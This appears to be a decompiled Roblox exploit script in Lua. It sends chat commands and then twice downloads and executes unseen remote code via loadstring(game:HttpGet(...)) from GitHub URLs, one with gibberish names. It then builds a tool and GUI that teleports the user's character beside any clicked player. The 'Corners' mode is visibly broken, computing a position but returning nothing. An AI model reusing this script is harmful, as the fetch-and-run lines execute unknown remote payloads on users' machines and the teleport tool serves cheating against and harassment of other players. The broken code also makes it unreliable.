
game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync('-gh 72833610987609')
task.wait(2)
game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync('-sit')
task.wait(1)
game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync('-renim')
loadstring(game:HttpGet('https://raw.githubusercontent.com/AstraOutlight/my-scripts/refs/heads/main/namertag'))()
loadstring(game:HttpGet('https://raw.githubusercontent.com/9274837292748/aawdadadadada/refs/heads/main/asasasaas'))()

local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer
local _Tool = Instance.new('Tool')

_Tool.Name = 'TeleportSelector'
_Tool.RequiresHandle = false
_Tool.CanBeDropped = false

local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'ChoiceGui'
_ScreenGui.ResetOnSpawn = false
_ScreenGui.Enabled = false

local v5 = _LocalPlayer

_ScreenGui.Parent = _LocalPlayer.WaitForChild(v5, 'PlayerGui')

local _Frame = Instance.new('Frame')

_Frame.Size = UDim2.new(0, 430, 0, 150)
_Frame.Position = UDim2.new(0.5, -215, 0.5, -75)
_Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_Frame.BackgroundTransparency = 0.1
_Frame.BorderSizePixel = 0
_Frame.Parent = _ScreenGui
Instance.new('UICorner', _Frame).CornerRadius = UDim.new(0, 12)

local _UIListLayout = Instance.new('UIListLayout', _Frame)

_UIListLayout.FillDirection = Enum.FillDirection.Horizontal
_UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
_UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
_UIListLayout.Padding = UDim.new(0, 10)

local function v11(p8, p9)
    local _TextButton = Instance.new('TextButton')

    _TextButton.Size = UDim2.new(0, 130, 0, 130)
    _TextButton.Text = p8
    _TextButton.Font = Enum.Font.GothamBlack
    _TextButton.TextScaled = true
    _TextButton.TextColor3 = Color3.new(1, 1, 1)
    _TextButton.BackgroundColor3 = p9
    _TextButton.AutoButtonColor = true
    Instance.new('UICorner', _TextButton).CornerRadius = UDim.new(0, 12)

    return _TextButton
end

local _Left = v11('\u{2190} Left', Color3.fromRGB(80, 80, 255))
local _Right = v11('Right \u{2192}', Color3.fromRGB(80, 255, 80))
local _ModeRegular = v11('Mode: Regular', Color3.fromRGB(255, 170, 50))

_Left.Parent = _Frame
_Right.Parent = _Frame
_ModeRegular.Parent = _Frame

local v15 = _LocalPlayer
local u16 = _LocalPlayer.GetMouse(v15)
local u17 = nil
local u18 = {
    'Regular',
    'Singular',
    'Corners',
}
local u19 = 1
local u20 = {
    Regular = 9,
    Singular = 6,
    Corners = 4.1,
}

local function v21()
    u19 = u19 % #u18 + 1
    _ModeRegular.Text = 'Mode: ' .. u18[u19]
end

_ModeRegular.MouseButton1Click:Connect(v21)
_Tool.Activated:Connect(function()
    if u16.Target then
        local _Model = u16.Target:FindFirstAncestorOfClass('Model')

        if _Model then
            local _Humanoid = _Model:FindFirstChildOfClass('Humanoid')
            local v24 = _Players:GetPlayerFromCharacter(_Model)

            if _Humanoid and (v24 and v24 ~= _LocalPlayer) then
                u17 = v24
                _ScreenGui.Enabled = true
            end
        end
    else
        return
    end
end)

local function u36(p25, p26)
    if p25 then
        local _HumanoidRootPart = p25:FindFirstChild('HumanoidRootPart')

        if _HumanoidRootPart then
            local v28 = u18[u19]

            if v28 == 'Regular' then
                local v29 = _HumanoidRootPart.Position + _HumanoidRootPart.CFrame.RightVector * p26 * u20.Regular

                return CFrame.new(v29, v29 + _HumanoidRootPart.CFrame.LookVector)
            end
            if v28 == 'Singular' then
                local v30 = _HumanoidRootPart.Position + _HumanoidRootPart.CFrame.RightVector * p26 * u20.Singular

                return CFrame.new(v30, v30 + _HumanoidRootPart.CFrame.LookVector)
            end
            if v28 == 'Corners' then
                local _CFrame = _HumanoidRootPart.CFrame
                local _Corners = u20.Corners
                local v33 = _CFrame.Position + _CFrame.RightVector * (_Corners * p26) + _CFrame.LookVector * _Corners
                local v34 = math.rad(-90 * p26)
                local v35 = _CFrame.LookVector * math.cos(v34) + _CFrame.RightVector * math.sin(v34)
                local _ = CFrame.new
                local _ = v33 + v35
            end
        end
    else
        return
    end
end
local function u39(p37)
    local v38 = u17 and _LocalPlayer.Character and (_LocalPlayer.Character:FindFirstChild('HumanoidRootPart') and u36(u17.Character, p37))

    if v38 then
        _LocalPlayer.Character:SetPrimaryPartCFrame(v38)
    end

    _ScreenGui.Enabled = false
    u17 = nil
end

_Left.MouseButton1Click:Connect(function()
    u39(-1)
end)
_Right.MouseButton1Click:Connect(function()
    u39(1)
end)

local v40 = _LocalPlayer

_Tool.Parent = _LocalPlayer.WaitForChild(v40, 'Backpack')
